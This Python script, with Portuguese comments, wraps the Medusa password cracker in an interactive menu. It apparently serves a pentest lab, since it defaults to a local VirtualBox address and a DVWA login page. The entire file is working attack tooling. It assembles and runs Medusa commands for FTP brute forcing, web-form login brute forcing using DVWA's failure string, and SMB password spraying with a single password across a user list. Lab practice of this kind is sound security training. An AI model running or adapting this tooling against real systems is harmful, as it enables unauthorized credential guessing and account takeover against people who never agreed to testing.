#!/usr/bin/env python3
import os
import subprocess
import sys

# Cores para output
GREEN = '\033[92m'
RED = '\033[91m'
RESET = '\033[0m'

def print_header():
    print(f"{GREEN}========================================{RESET}")
    print(f"{GREEN}    Medusa Helper - Automação de Audit  {RESET}")
    print(f"{GREEN}========================================{RESET}")

def get_input(prompt, default=None):
    if default:
        user_input = input(f"{prompt} [{default}]: ")
        return user_input if user_input else default
    else:
        return input(f"{prompt}: ")

def run_attack(module, target, user_list, pass_list, extra_args=""):
    print(f"\n{GREEN}[*] Iniciando ataque no módulo {module}...{RESET}")
    
    # Monta o comando
    # -M: Módulo
    # -h: Host
    # -U: User List
    # -P: Password List
    # -e ns: Vefifica senhas vazias (n) e mesmas do usuário (s)
    # -v 4: Verbose level
    
    cmd = [
        "medusa",
        "-h", target,
        "-U", user_list,
        "-P", pass_list,
        "-M", module,
        "-e", "ns",
        "-v", "4"
    ]
    
    if extra_args:
        cmd.extend(extra_args.split())

    print(f"Comando: {' '.join(cmd)}")
    
    try:
        subprocess.run(cmd)
    except FileNotFoundError:
        print(f"{RED}[!] Erro: Medusa não encontrado. Instale com 'sudo apt install medusa'{RESET}")
    except Exception as e:
        print(f"{RED}[!] Erro inesperado: {e}{RESET}")

def main():
    print_header()
    
    # Configurações Padrão
    base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    default_users = os.path.join(base_dir, "lists", "users.txt")
    default_pass = os.path.join(base_dir, "lists", "passwords.txt")
    
    target = get_input("Alvo (IP)", "192.168.56.101")
    user_list = get_input("Lista de Usuários", default_users)
    pass_list = get_input("Lista de Senhas", default_pass)
    
    while True:
        print("\nEscolha o ataque:")
        print("1. FTP (Força Bruta)")
        print("2. Web Form (DVWA - Exemplo)")
        print("3. SMB (Password Spraying)")
        print("0. Sair")
        
        choice = input("Opção: ")
        
        if choice == "1":
            run_attack("ftp", target, user_list, pass_list)
        elif choice == "2":
            print(f"\n{GREEN}[*] Configurando ataque Web...{RESET}")
            # Para web-form, precisamos de parâmetros extras complexos
            form_url = get_input("URL Relativa", "/dvwa/vulnerabilities/brute/")
            form_data = 'username=^USER^&password=^PASS^&Login=Login'
            deny_signal = "incorrect"
            
            extra = f'-m FORM:"{form_url}" -m FORM-DATA:"{form_data}" -m DENY-SIGNAL:"{deny_signal}"'
            run_attack("web-form", target, user_list, pass_list, extra)
            
        elif choice == "3":
            print(f"\n{GREEN}[*] Configurando SMB Spraying...{RESET}")
            single_pass = get_input("Senha única para Spraying (Enter para usar lista)", "admin")
            
            if single_pass:
                # Modificamos o comando manualmente para usar -p ao invés de -P
                cmd = ["medusa", "-h", target, "-U", user_list, "-p", single_pass, "-M", "smbnt", "-v", "4"]
                print(f"Comando: {' '.join(cmd)}")
                try:
                    subprocess.run(cmd)
                except FileNotFoundError:
                    print(f"{RED}[!] Medusa não encontrado.{RESET}")
            else:
                run_attack("smbnt", target, user_list, pass_list)
                
        elif choice == "0":
            print("Saindo...")
            break
        else:
            print("Opção inválida!")

if __name__ == "__main__":
    main()
